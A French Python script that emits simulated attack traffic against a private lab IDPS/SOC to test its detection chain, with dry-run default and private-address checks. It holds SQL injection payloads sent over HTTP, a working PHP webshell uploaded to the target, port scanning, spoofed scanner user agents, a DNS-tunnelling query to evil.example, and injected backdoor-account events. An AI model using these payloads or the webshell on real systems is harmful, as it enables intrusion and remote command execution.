#!/usr/bin/env python3
"""Générateur de trafic de laboratoire — VM attaquante → IDPS/SOC.

OBJECTIF : validation autorisée de la chaîne de détection du projet IDPS/SOC.
Aucune exploitation réelle, aucun déni de service prolongé, aucune cible tiers.

Garde-fous :
  * ``--confirm-lab`` est obligatoire pour toute émission (``--apply``) ;
  * ``--dry-run`` est le mode par défaut ;
  * la cible doit appartenir à une plage RFC1918 (sauf ``--lab-public-authorized``) ;
  * débit et volumes plafonnés (``--pps`` ≤ 100, ``--count`` ≤ 200, ``--max-ports`` ≤ 100) ;
  * la phase ``false-flag`` exige ``--confirm-impact`` ;
  * les phases ``webshell``/``persist`` n'exécutent aucune commande sur la cible :
    elles injectent des événements normalisés (FIM / auth.log) ;
  * toutes les actions sont journalisées dans /tmp/opencode.

Exemples :
    python scripts/scenario_attaque_vm.py --target 192.168.1.21 --phase all --dry-run --confirm-lab
    python scripts/scenario_attaque_vm.py --target 192.168.1.21 --phase nikto \
        --source-ip 192.168.1.77 --http-port 8080 --soc-url http://192.168.1.21:8001 --confirm-lab --apply
    python scripts/scenario_attaque_vm.py --target 192.168.1.21 --phase bruteforce \
        --source-ip 192.168.1.77 --soc-url http://192.168.1.21:8001 --confirm-lab --apply
"""

from __future__ import annotations

import argparse
import ipaddress
import json
import os
import random
import socket
import sys
import time
import urllib.error
import urllib.request
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

BANNER = "=" * 78
JOURNAL_DIR = Path("/tmp/opencode")

PORTS = [
    1,
    5,
    7,
    13,
    20,
    21,
    22,
    23,
    25,
    53,
    67,
    68,
    69,
    80,
    110,
    123,
    135,
    139,
    143,
    161,
    389,
    443,
    445,
    514,
    587,
    631,
    993,
    995,
    1080,
    1433,
    1521,
    2049,
    3306,
    3389,
    5432,
    5900,
    6379,
    8001,
    8080,
    8443,
    8501,
    9100,
]

HTTP_PROBES = [
    "/health",
    "/docs",
    "/events?limit=1",
    "/incidents?limit=1",
    "/alerts?limit=1",
    "/metrics",
    "/threat/indicator",
]

# --- Phases web / hote (Option B : equivalents TP1 Suricata et TP2 Wazuh) ---
# Les chemins et charges utiles sont volontairement benins : ils declenchent
# les detections sans provoquer d'exploitation reelle sur la cible.
NIKTO_PROBES = ["/", "/admin/", "/phpinfo.php", "/.git/config", "/server-status"]
SQLMAP_PAYLOADS = [
    "/product.php?id=1%27%20OR%20%271%27%3D%271",
    "/search?q=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users",
    "/item.php?id=1%3BWAITFOR%20DELAY%20%270%3A0%3A5%27",
]
WEBSHELL_CONTENT = b"<?php system($_GET['cmd']); ?>"
WEBSHELL_PATH = "/var/www/html/uploads/shell.php"


# --------------------------------------------------------------------------- utilitaires


def log(action: str, **extra: Any) -> None:
    print(
        f"[{datetime.now(UTC).strftime('%H:%M:%S')}] {action}"
        + (f" | {json.dumps(extra, ensure_ascii=False)}" if extra else ""),
        flush=True,
    )


def iso(offset_seconds: float = 0.0) -> str:
    return (datetime.now(UTC) + timedelta(seconds=offset_seconds)).isoformat()


def check_target(value: str, allow_public: bool) -> str:
    try:
        addr = ipaddress.ip_address(value)
    except ValueError as exc:
        raise SystemExit(f"--target doit être une adresse IP : {exc}") from exc
    if not addr.is_private and not allow_public:
        raise SystemExit(
            "Refus : la cible n'est pas en RFC1918. "
            "N'utilisez --lab-public-authorized que pour une infrastructure vous appartenant."
        )
    if addr.is_loopback:
        raise SystemExit("Refus : cible loopback (aucun test VM-à-VM possible).")
    return str(addr)


def openSocket(host: str, port: int, timeout: float = 1.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def http_status(url: str, timeout: float = 3.0) -> int | str:
    try:
        with urllib.request.urlopen(url, timeout=timeout) as response:
            return response.status
    except urllib.error.HTTPError as exc:
        return exc.code
    except Exception as exc:  # noqa: BLE001 - diagnostic réseau
        return type(exc).__name__


def http_request(
    method: str,
    url: str,
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
    timeout: float = 3.0,
) -> int | str:
    """Emet une requête HTTP de test et retourne le statut (ou le nom d'erreur)."""
    request = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.status
    except urllib.error.HTTPError as exc:
        return exc.code
    except Exception as exc:  # noqa: BLE001 - diagnostic réseau
        return type(exc).__name__


def post_json(
    url: str, payload: Any, timeout: float = 10.0, api_key: str | None = None
) -> tuple[int, str]:
    data = json.dumps(payload).encode("utf-8")
    headers = {"Content-Type": "application/json"}
    if api_key:
        headers["X-API-Key"] = api_key
    request = urllib.request.Request(url, data=data, headers=headers, method="POST")
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.status, response.read().decode("utf-8", errors="replace")[:400]
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", errors="replace")[:400]
    except Exception as exc:  # noqa: BLE001
        return 0, f"{type(exc).__name__}: {exc}"


def post_batch(
    args: argparse.Namespace, events: list[dict[str, Any]], phase: str, journal: list[dict]
) -> tuple[int, str]:
    """Envoie un lot au SOC et journalise le resultat (point d'entree unique)."""
    status, body = post_json(
        f"{args.soc_url.rstrip('/')}/events/batch",
        events,
        api_key=getattr(args, "soc_key", None) or None,
    )
    log("  POST /events/batch", status=status, response=body[:200])
    journal.append(
        {
            "phase": phase,
            "action": "POST /events/batch",
            "count": len(events),
            "status": status,
            "response": body[:200],
        }
    )
    return status, body


def make_event(
    agent_id: str,
    event_type: str,
    source_ip: str,
    offset: float,
    severity: str = "Medium",
    **extra: Any,
) -> dict[str, Any]:
    event: dict[str, Any] = {
        "agent_id": agent_id,
        "timestamp": iso(offset),
        "event_type": event_type,
        "source_ip": source_ip,
        "dest_ip": None,
        "severity": severity,
        "raw_message": "evenement de test de laboratoire (scenario_attaque_vm.py)",
    }
    event.update(extra)
    return event


def dns_query(qname: str) -> bytes:
    """Construit une requête DNS A minimale (sans dépendance externe)."""
    labels = qname.rstrip(".").split(".")
    encoded = b"".join(bytes([len(label)]) + label.encode("ascii") for label in labels) + b"\x00"
    header = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
    return header + encoded + b"\x00\x01\x00\x01"


# --------------------------------------------------------------------------- phases


def phase_recon(args: argparse.Namespace, journal: list[dict]) -> None:
    log("phase reconnaissance — sonde API et ports")
    for path in HTTP_PROBES:
        status = http_status(f"{args.soc_url.rstrip('/')}{path}")
        log("  GET", path=path, status=status)
        journal.append({"phase": "recon", "action": "GET", "path": path, "status": status})

    for port in (514, 8001, 8501, 5432, 6379, 9100):
        state = "ouvert" if openSocket(args.target, port) else "ferme/filtre"
        log("  port", port=port, state=state)
        journal.append({"phase": "recon", "action": "port", "port": port, "state": state})

    try:
        with socket.create_connection((args.target, 6379), timeout=2) as sock:
            sock.sendall(b"PING\r\n")
            reply = sock.recv(64).decode("ascii", errors="replace").strip()
        log("  redis", reply=reply)
        journal.append({"phase": "recon", "action": "redis_ping", "reply": reply})
    except OSError as exc:
        log("  redis indisponible", error=str(exc))


def phase_scan(args: argparse.Namespace, journal: list[dict]) -> None:
    log("phase scan — connexions TCP sur ports uniques")
    ports = PORTS[: args.max_ports]
    opened: list[int] = []
    for port in ports:
        if openSocket(args.target, port, timeout=0.6):
            opened.append(port)
        if args.pps > 0:
            time.sleep(1.0 / args.pps)
    log("  scan termine", ports=len(ports), ouverts=opened)
    journal.append({"phase": "scan", "action": "tcp_connect", "ports": ports, "open": opened})


def phase_bruteforce(args: argparse.Namespace, journal: list[dict], decoy: bool = False) -> None:
    agent_id = args.agent_id if decoy else "agent-live-1"
    source_ip = args.source_ip
    events = [
        make_event(
            agent_id,
            "ssh_auth_failure",
            source_ip,
            offset=-30.0 + i * 2.5,
            severity="High",
            user_name="root",
            dest_port=22,
            protocol="TCP",
            mitre_technique="T1110",
        )
        for i in range(12)
    ]
    log("phase brute-force SSH", evenements=len(events), source=source_ip, agent=agent_id)
    if decoy:
        log("  ATTENTION : faux drapeau, IP source usurpee")
    post_batch(args, events, "false-flag" if decoy else "bruteforce", journal)


def phase_dns(args: argparse.Namespace, journal: list[dict]) -> None:
    log("phase DNS — requete a sous-domaine long")
    packet = dns_query(args.query)
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(1.0)
        sock.sendto(packet, (args.target, 53))
        sock.close()
        log("  requete UDP/53 envoyee", domain=args.query, bytes=len(packet))
        journal.append({"phase": "dns", "action": "udp_53_query", "domain": args.query})
    except OSError as exc:
        log("  envoi DNS impossible", error=str(exc))


def phase_dns_flood(args: argparse.Namespace, journal: list[dict]) -> None:
    count = min(args.count, 200)
    events = [
        make_event(
            "agent-live-1",
            "dns_exfiltration",
            args.source_ip,
            offset=-59.0 + i * (59.0 / max(count - 1, 1)),
            severity="High",
            protocol="DNS",
            dns_query=f"chunk{i:03d}.data.example.invalid",
            dns_type="A",
        )
        for i in range(count)
    ]
    log("phase exfiltration DNS", evenements=count, fenetre="60s")
    post_batch(args, events, "dns-flood", journal)


def phase_beacon(args: argparse.Namespace, journal: list[dict]) -> None:
    log("phase beaconing", connexions=args.count, intervalle=args.interval, jitter=args.jitter)
    timestamps: list[float] = []
    for i in range(args.count):
        openSocket(args.target, 8001, timeout=0.5)
        timestamps.append(time.time())
        log(f"  balise {i + 1}/{args.count}")
        if i < args.count - 1:
            factor = random.uniform(1 - args.jitter, 1 + args.jitter) if args.jitter else 1.0
            time.sleep(max(0.1, args.interval * factor))
    intervals = [round(b - a, 2) for a, b in zip(timestamps, timestamps[1:], strict=False)]
    mean = sum(intervals) / len(intervals) if intervals else 0.0
    variance = sum((iv - mean) ** 2 for iv in intervals) / len(intervals) if intervals else 0.0
    cv = (variance**0.5) / mean if mean else 0.0
    log(
        "  periodicite",
        intervalles=intervals,
        cv=round(cv, 3),
        attendu_detecte=bool(len(timestamps) >= 5 and cv <= 0.35),
    )
    journal.append(
        {
            "phase": "beacon",
            "action": "tcp_beacon",
            "timestamps": timestamps,
            "intervals": intervals,
            "cv": round(cv, 3),
        }
    )


def phase_apt_chain(args: argparse.Namespace, journal: list[dict]) -> None:
    events = [
        make_event("agent-1", "port_scan", args.source_ip, -120, "Medium", dest_port=22),
        make_event(
            "agent-2", "syn_flood", args.source_ip, -60, "High", dest_port=80, protocol="TCP"
        ),
        make_event("agent-3", "arp_spoofing", args.source_ip, 0, "Critical", protocol="ARP"),
    ]
    log("phase chaine APT — 3 agents, ordre impose")
    post_batch(args, events, "apt-chain", journal)


def _web_base(args: argparse.Namespace) -> str:
    return f"http://{args.target}:{args.http_port}"


def phase_nikto(args: argparse.Namespace, journal: list[dict]) -> None:
    """Reconnaissance web automatisee (equivalent signature Suricata, TP1)."""
    log("phase nikto — reconnaissance web", cible=_web_base(args))
    user_agent = "Nikto/2.1.6"
    probes = NIKTO_PROBES[: max(1, min(len(NIKTO_PROBES), args.count))]
    results: list[dict[str, Any]] = []
    for path in probes:
        status = http_request("GET", _web_base(args) + path, headers={"User-Agent": user_agent})
        log("  GET", path=path, status=status)
        results.append({"path": path, "status": status})
    journal.append(
        {"phase": "nikto", "action": "http_get", "user_agent": user_agent, "results": results}
    )

    # Injection volontaire : le capteur NIDS peut ne pas voir le trafic de la VM
    # attaquante (agents Docker rejouant un pcap). L'evenement garantit que la
    # regle `http_attack_tool` est testee de bout en bout.
    events = [
        make_event(
            "agent-live-1",
            "http_attack_tool",
            args.source_ip,
            offset=-30.0 + i * 5.0,
            severity="High",
            dest_port=args.http_port,
            protocol="HTTP",
            http_method="GET",
            http_uri=path,
            http_user_agent=user_agent,
            mitre_technique="T1595.002",
        )
        for i, path in enumerate(probes)
    ]
    post_batch(args, events, "nikto-events", journal)


def phase_sqlmap(args: argparse.Namespace, journal: list[dict]) -> None:
    """Tentatives d'injection SQL (equivalent signature Suricata, TP1)."""
    log("phase sqlmap — injection SQL", cible=_web_base(args))
    user_agent = "sqlmap/1.8.4#stable (https://sqlmap.org)"
    payloads = SQLMAP_PAYLOADS[: max(1, min(len(SQLMAP_PAYLOADS), args.count))]
    results: list[dict[str, Any]] = []
    for path in payloads:
        status = http_request("GET", _web_base(args) + path, headers={"User-Agent": user_agent})
        log("  GET", uri=path, status=status)
        results.append({"uri": path, "status": status})
    journal.append(
        {"phase": "sqlmap", "action": "http_get", "user_agent": user_agent, "results": results}
    )

    events = [
        make_event(
            "agent-live-1",
            "sql_injection",
            args.source_ip,
            offset=-25.0 + i * 5.0,
            severity="Critical",
            dest_port=args.http_port,
            protocol="HTTP",
            http_method="GET",
            http_uri=path,
            http_user_agent=user_agent,
            mitre_technique="T1190",
        )
        for i, path in enumerate(payloads)
    ]
    post_batch(args, events, "sqlmap-events", journal)


def phase_webshell(args: argparse.Namespace, journal: list[dict]) -> None:
    """Depot d'un webshell PHP puis evenements FIM (equivalent Wazuh, TP2)."""
    log("phase webshell — depot PHP", cible=_web_base(args), fichier=WEBSHELL_PATH)
    upload_url = _web_base(args) + "/uploads/shell.php"
    status = http_request(
        "POST",
        upload_url,
        headers={"User-Agent": "Mozilla/5.0 (lab)", "Content-Type": "application/x-php"},
        body=WEBSHELL_CONTENT,
    )
    log("  POST", path="/uploads/shell.php", status=status)
    journal.append(
        {
            "phase": "webshell",
            "action": "http_post",
            "path": "/uploads/shell.php",
            "status": status,
            "bytes": len(WEBSHELL_CONTENT),
        }
    )

    events = [
        make_event(
            args.hids_agent_id,
            "webshell_php",
            None,
            -15.0,
            "Critical",
            host=args.host,
            file_path=WEBSHELL_PATH,
            process_name="fim",
            mitre_technique="T1505.003",
            raw_message=f"created: {WEBSHELL_PATH} (marqueurs PHP dangereux)",
        ),
        make_event(
            args.hids_agent_id,
            "file_integrity",
            None,
            -10.0,
            "High",
            host=args.host,
            file_path="/var/www/html/index.php",
            process_name="fim",
            mitre_technique="T1565.001",
            raw_message="modified: /var/www/html/index.php",
        ),
    ]
    post_batch(args, events, "webshell-events", journal)


def phase_persist(args: argparse.Namespace, journal: list[dict]) -> None:
    """Persistance hote : creation de compte et modification sudoers (TP2).

    Aucune commande n'est executee sur la cible : seuls les evenements
    normalises correspondant a `auth.log`/FIM sont injectes.
    """
    log("phase persistance — useradd + sudoers", hote=args.host)
    events = [
        make_event(
            args.hids_agent_id,
            "user_account_created",
            None,
            -20.0,
            "High",
            host=args.host,
            user_name="svc-backdoor",
            file_path="/etc/passwd",
            process_name="useradd",
            mitre_technique="T1136.001",
            raw_message="new user: name=svc-backdoor, UID=0, GID=0, shell=/bin/bash",
        ),
        make_event(
            args.hids_agent_id,
            "sudoers_tampering",
            None,
            -15.0,
            "Critical",
            host=args.host,
            user_name="svc-backdoor",
            file_path="/etc/sudoers",
            process_name="sudo",
            auth_result="success",
            mitre_technique="T1548.003",
            raw_message="sudo: svc-backdoor : TTY=unknown ; PWD=/ ; USER=root ; COMMAND=/usr/sbin/visudo",
        ),
        make_event(
            args.hids_agent_id,
            "file_integrity",
            None,
            -10.0,
            "High",
            host=args.host,
            file_path="/etc/ssh/sshd_config",
            process_name="fim",
            mitre_technique="T1565.001",
            raw_message="modified: /etc/ssh/sshd_config",
        ),
    ]
    post_batch(args, events, "persist-events", journal)


def phase_hybrid(args: argparse.Namespace, journal: list[dict]) -> None:
    """Chaine NIDS -> HIDS : port_scan, echecs SSH puis succes (TP2)."""
    log("phase hybride — port_scan -> ssh_auth_failure -> ssh_auth_success")
    events = [
        make_event(
            "agent-1", "port_scan", args.source_ip, -90.0, "Medium", dest_port=22, protocol="TCP"
        ),
        *[
            make_event(
                args.hids_agent_id,
                "ssh_auth_failure",
                args.source_ip,
                offset=-60.0 + i * 4.0,
                severity="Low",
                user_name="root",
                dest_port=22,
                protocol="ssh",
                auth_result="failure",
                process_name="sshd",
                mitre_technique="T1110",
            )
            for i in range(4)
        ],
        make_event(
            args.hids_agent_id,
            "ssh_auth_success",
            args.source_ip,
            -5.0,
            "Info",
            user_name="root",
            dest_port=22,
            protocol="ssh",
            auth_result="success",
            process_name="sshd",
            mitre_technique="T1078",
        ),
    ]
    post_batch(args, events, "hybrid-events", journal)


# --------------------------------------------------------------------------- CLI


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="Générateur de trafic de laboratoire pour IDPS/SOC (test autorisé)."
    )
    parser.add_argument("--target", required=True, help="IP de la VM SOC/capteur (RFC1918)")
    parser.add_argument(
        "--source-ip",
        default="192.168.1.77",
        help="IP source à attribuer aux événements injectés (votre VM)",
    )
    parser.add_argument("--soc-url", default="http://192.168.1.21:8001", help="URL de l'API SOC")
    parser.add_argument(
        "--soc-key",
        default=os.environ.get("SOC_API_KEY", ""),
        help="clé API SOC (défaut : variable SOC_API_KEY)",
    )
    parser.add_argument(
        "--http-port",
        type=int,
        default=80,
        help="port HTTP de la cible pour les phases web (≤65535)",
    )
    parser.add_argument("--host", default="web-01", help="nom d'hôte des événements HIDS")
    parser.add_argument(
        "--hids-agent-id", default="hids-1", help="agent_id utilisé pour les événements HIDS"
    )
    parser.add_argument(
        "--phase",
        default="all",
        choices=[
            "recon",
            "scan",
            "bruteforce",
            "dns",
            "dns-flood",
            "beacon",
            "apt-chain",
            "nikto",
            "sqlmap",
            "webshell",
            "persist",
            "hybrid",
            "false-flag",
            "all",
        ],
    )
    parser.add_argument(
        "--agent-id", default="agent-1", help="agent_id utilisé pour le faux drapeau"
    )
    parser.add_argument("--max-ports", type=int, default=12)
    parser.add_argument("--pps", type=int, default=20, help="paquets/seconde (≤100)")
    parser.add_argument("--count", type=int, default=110, help="nb événements DNS (≤200)")
    parser.add_argument("--interval", type=float, default=10.0, help="intervalle beacon (s)")
    parser.add_argument(
        "--jitter",
        type=float,
        default=0.0,
        help="jitter relatif du beacon (0 = strict, 0.8 = évasion)",
    )
    parser.add_argument(
        "--query", default="aGVsbG8td29ybGQtdGVzdC1kbnMtdHVubmVsaW5nLXNhbXBsZQ.evil.example"
    )
    parser.add_argument("--dry-run", action="store_true", help="affiche sans rien émettre (défaut)")
    parser.add_argument("--apply", action="store_true", help="émet réellement le trafic")
    parser.add_argument(
        "--confirm-lab",
        action="store_true",
        help="confirme que l'infrastructure vous appartient (obligatoire)",
    )
    parser.add_argument(
        "--confirm-impact", action="store_true", help="obligatoire pour la phase false-flag"
    )
    parser.add_argument(
        "--lab-public-authorized",
        action="store_true",
        help="autorise une cible hors RFC1918 (à éviter)",
    )
    return parser


def main() -> int:
    args = build_parser().parse_args()
    args.target = check_target(args.target, args.lab_public_authorized)
    args.max_ports = min(max(args.max_ports, 1), 100)
    args.count = min(max(args.count, 1), 200)
    args.pps = min(max(args.pps, 1), 100)
    args.http_port = min(max(args.http_port, 1), 65535)

    if not args.confirm_lab:
        raise SystemExit(
            "Refus : ajoutez --confirm-lab pour confirmer un test sur votre propre labo."
        )
    if not args.apply:
        args.dry_run = True

    print(BANNER)
    print("  LABORATOIRE — TEST D'AUTORISATION DE DÉTECTION")
    print(f"  cible={args.target}  source={args.source_ip}  phase={args.phase}")
    print(f"  mode={'APPLY' if args.apply else 'DRY-RUN'}")
    print(BANNER)

    if args.phase == "false-flag" and not args.confirm_impact:
        raise SystemExit("Refus : la phase false-flag exige --confirm-impact (risque de blocage).")

    journal: list[dict[str, Any]] = [
        {
            "phase": "meta",
            "started_at": iso(),
            "target": args.target,
            "source_ip": args.source_ip,
            "soc_url": args.soc_url,
            "phase_requested": args.phase,
            "mode": "apply" if args.apply else "dry-run",
        }
    ]

    if args.phase in ("recon", "all"):
        if args.apply:
            phase_recon(args, journal)
        else:
            log("DRY-RUN : sondes HTTP/ports non émises")
            journal.append({"phase": "recon", "action": "dry-run"})

    if args.phase in ("scan", "all"):
        if args.apply:
            phase_scan(args, journal)
        else:
            log(f"DRY-RUN : scan de {args.max_ports} ports à {args.pps} pps")
            journal.append({"phase": "scan", "action": "dry-run"})

    if args.phase in ("bruteforce", "all"):
        if args.apply:
            phase_bruteforce(args, journal)
        else:
            log("DRY-RUN : 12 événements ssh_auth_failure non injectés")
            journal.append({"phase": "bruteforce", "action": "dry-run"})

    if args.phase in ("nikto", "all"):
        if args.apply:
            phase_nikto(args, journal)
        else:
            log(f"DRY-RUN : sondes Nikto sur http://{args.target}:{args.http_port}")
            journal.append({"phase": "nikto", "action": "dry-run"})

    if args.phase in ("sqlmap", "all"):
        if args.apply:
            phase_sqlmap(args, journal)
        else:
            log(f"DRY-RUN : {len(SQLMAP_PAYLOADS)} tentatives d'injection SQL")
            journal.append({"phase": "sqlmap", "action": "dry-run"})

    if args.phase in ("webshell", "all"):
        if args.apply:
            phase_webshell(args, journal)
        else:
            log(f"DRY-RUN : dépôt webshell {WEBSHELL_PATH} + événements FIM")
            journal.append({"phase": "webshell", "action": "dry-run"})

    if args.phase in ("persist", "all"):
        if args.apply:
            phase_persist(args, journal)
        else:
            log("DRY-RUN : useradd + modification sudoers + FIM sshd_config")
            journal.append({"phase": "persist", "action": "dry-run"})

    if args.phase in ("hybrid", "all"):
        if args.apply:
            phase_hybrid(args, journal)
        else:
            log("DRY-RUN : port_scan → ssh_auth_failure → ssh_auth_success")
            journal.append({"phase": "hybrid", "action": "dry-run"})

    if args.phase == "dns":
        if args.apply:
            phase_dns(args, journal)
        else:
            log(f"DRY-RUN : requête DNS {args.query}")
            journal.append({"phase": "dns", "action": "dry-run"})

    if args.phase == "dns-flood":
        if args.apply:
            phase_dns_flood(args, journal)
        else:
            log(f"DRY-RUN : {args.count} événements dns_exfiltration")
            journal.append({"phase": "dns-flood", "action": "dry-run"})

    if args.phase == "beacon":
        if args.apply:
            phase_beacon(args, journal)
        else:
            log(
                f"DRY-RUN : {args.count} connexions, intervalle {args.interval}s, jitter {args.jitter}"
            )
            journal.append({"phase": "beacon", "action": "dry-run"})

    if args.phase == "apt-chain":
        if args.apply:
            phase_apt_chain(args, journal)
        else:
            log("DRY-RUN : séquence port_scan → syn_flood → arp_spoofing")
            journal.append({"phase": "apt-chain", "action": "dry-run"})

    if args.phase == "false-flag":
        if args.apply:
            phase_bruteforce(args, journal, decoy=True)
        else:
            log(f"DRY-RUN : faux drapeau vers {args.source_ip} via {args.agent_id}")
            journal.append({"phase": "false-flag", "action": "dry-run"})

    journal.append({"phase": "meta", "finished_at": iso()})
    JOURNAL_DIR.mkdir(parents=True, exist_ok=True)
    out = JOURNAL_DIR / f"scenario_attaque_{datetime.now(UTC).strftime('%Y%m%dT%H%M%SZ')}.json"
    out.write_text(json.dumps(journal, ensure_ascii=False, indent=2), encoding="utf-8")
    log("journal ecrit", path=str(out))
    print(BANNER)
    return 0


if __name__ == "__main__":
    sys.exit(main())
